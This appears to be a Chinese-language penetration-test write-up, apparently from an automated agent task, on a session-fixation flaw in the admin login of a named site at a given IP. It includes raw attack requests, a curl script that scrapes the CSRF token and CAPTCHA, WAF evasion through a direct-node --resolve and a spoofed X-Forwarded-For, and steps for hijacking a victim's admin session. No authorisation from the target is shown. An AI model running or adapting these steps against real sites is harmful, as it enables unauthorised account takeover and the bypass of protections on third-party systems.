# 预认证会话固定：后台登录页无条件采纳客户端自选 PORTAL_SID

## 原理

`/admin/login.php` 用 `PORTAL_SID` 作为 PHP 会话键（PHP 文件 session handler），但**无条件采纳**客户端送来的值：

- 不回置、不校验、不 `session_regenerate_id()`
- 直接在该 ID 下签发 `csrf` 隐藏值与 4 位明文验证码（`#captchaBtn`）
- 凭证校验、错误回显都在这个会话上进行
- 响应头不发 `Set-Cookie`

于是攻击者可以拿任意已知值（`1`、`admin`、自选 26 位串）预置会话，并把该会话"递"给受害者。Cookie 属性为 `path=/; HttpOnly; SameSite=Lax`，**无 Secure**，明文 HTTP 或中间人场景也能注入。

## 前置条件

1. 目标后台登录页匿名可达，会话键可控（本目标 Cookie 名 `PORTAL_SID`）
2. 能直连 443 且不经过拦截 curl 的 WAF：`--resolve` 到无 WAF 的同 vhost 节点（本目标 64.118.147.24），带浏览器 UA
3. 能把 Cookie 写进受害者浏览器：同站 XSS / HTTP 中间人 / 共享终端
4. 需要单次请求内完成 GET（取 csrf+captcha）→ POST（≤2 秒，同一 Cookie），否则验证码失效

## 验证步骤（2026-11-03 19:22Z 原文）

### 1) 自选短 SID，观察是否被替换

```
GET /admin/login.php HTTP/1.1
Host: b472x.com
Cookie: PORTAL_SID=1
User-Agent: <浏览器UA>
```

→ `HTTP/2 200`，2606 字节，**响应头无 `Set-Cookie`**，页面正常输出：

```html
<input type="hidden" name="csrf" value="<32位>">
<button id="captchaBtn">1960</button>
```

### 2) 用该 SID 及其签发的 csrf/captcha 提交错误口令

```
POST /admin/login.php HTTP/1.1
Host: b472x.com
Cookie: PORTAL_SID=1
X-Forwarded-For: 10.30.0.2
Content-Type: application/x-www-form-urlencoded

csrf=<上一步值>&username=admin&password=wrongpw&captcha=<上一步值>
```

→ `HTTP/2 200`，2740 字节，正文「账号或密码错误」。

csrf 与验证码都通过 ⇒ 服务端读的正是 `SID=1` 这个会话，凭证校验就发生在我方已知的会话键上。

### 3) 任意 26 位自选串同样被采纳

```
GET /admin/login.php  Cookie: PORTAL_SID=abcdefghijabcdefghijabcdefgh
→ 200，无 Set-Cookie；再 POST 其 csrf/captcha → 200 / 2740
```

### 4) 对照组

- 完全不带 Cookie 请求 `/admin/`：响应 `Set-Cookie: PORTAL_SID=<新值>; path=/; HttpOnly; SameSite=Lax`
- `PORTAL_SID=a.b`（含非法字符 `.`）：回 4012 字符的会话警告页（`Session ID is too long or contains illegal characters`）

## 判据

| 现象 | 结论 |
|---|---|
| GET 200 / 无 Set-Cookie / 页面有 csrf 与验证码 | 客户端 SID 被采纳（固定成立） |
| POST 同一 Cookie → 200 / 2740B「账号或密码错误」 | csrf+验证码在该 SID 下校验通过，会话确实挂在我方 ID |
| GET 响应 Set-Cookie 了别的值 | 不采纳客户端 SID，此路不成立 |
| POST 200 / 2734B「验证码错误」 | 取的不是该会话的最新验证码，或超过了时效 |

## 利用（把固定变成接管）

1. 预置 `PORTAL_SID=<我方已知值>` 到受害者浏览器；
2. 受害者在该会话上登录成功；
3. 我方带同一 Cookie 访问后台即共享其会话；
4. 登录成功后 SID 是否轮换仍需登录后再验一次（若轮换，固定只在登录前有效，需配合 CSRF/交互劫持）。

## 失败常见原因

- **403 / 1126「网站防火墙」**：节点前置 WAF，换 `--resolve` 节点并补浏览器 UA
- **2734「验证码错误」**：GET→POST 间隔过长、或换了 cookie jar；必须 2 秒内、同一 jar、同一 SID
- **4012 警告页**：SID 含 `a.b` 之类非法字符，自选时只用 `A-Za-z0-9`
- 只固定 SID 不会自动拿账号，低危的根因就在这里，报告时要写清"需要注入通道"这一前提

## 原始产物

`/app/data/tasks/8/i_authlogic/evidence_session_fixation.txt`、`hdr_sid.txt`、`sid1_ev.html`、`fix_ev.html`

## curl 复现脚本

```bash
#!/bin/bash
# 前置：$UA 设为浏览器 UA；节点选不挂 WAF 的直连 IP
H=b472x.com; IP=64.118.147.24; UA='Mozilla/5.0 ... Chrome/120.0 Safari/537.36'
SID=${1:-1}
D=$(mktemp -d)

# 0) 自选 SID 是否被回置
curl -sk -D "$D/hdr.txt" -o "$D/page.html" --resolve $H:443:$IP -A "$UA" \
  -b "PORTAL_SID=$SID" "https://$H/admin/login.php"
grep -qi '^set-cookie:' "$D/hdr.txt" && echo "[!] Set-Cookie 存在，客户端 SID 未被采纳" || echo "[+] 无 Set-Cookie，SID 被采纳"

# 1) 取该 SID 的 csrf/captcha 并立即校验
CS=$(grep -oP 'name="csrf" value="\K[^"]+' "$D/page.html")
CP=$(grep -oP 'captchaBtn[^>]*>\K[0-9]{4}' "$D/page.html")
[ -z "$CS" ] || [ -z "$CP" ] && { echo "[!] 取 csrf/captcha 失败"; exit 1; }
curl -sk -o "$D/post.html" -w '[POST] %{http_code} %{size_download}\n' --resolve $H:443:$IP -A "$UA" \
  -b "PORTAL_SID=$SID" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary "csrf=$CS&username=admin&password=wrongpw&captcha=$CP" \
  "https://$H/admin/login.php"
grep -oE '账号或密码错误|验证码错误|尝试次数过多|会话失效' "$D/post.html" | head -1

# 判据：200 / 2740B「账号或密码错误」= 固定成立（csrf+验证码在该 SID 下有效）
```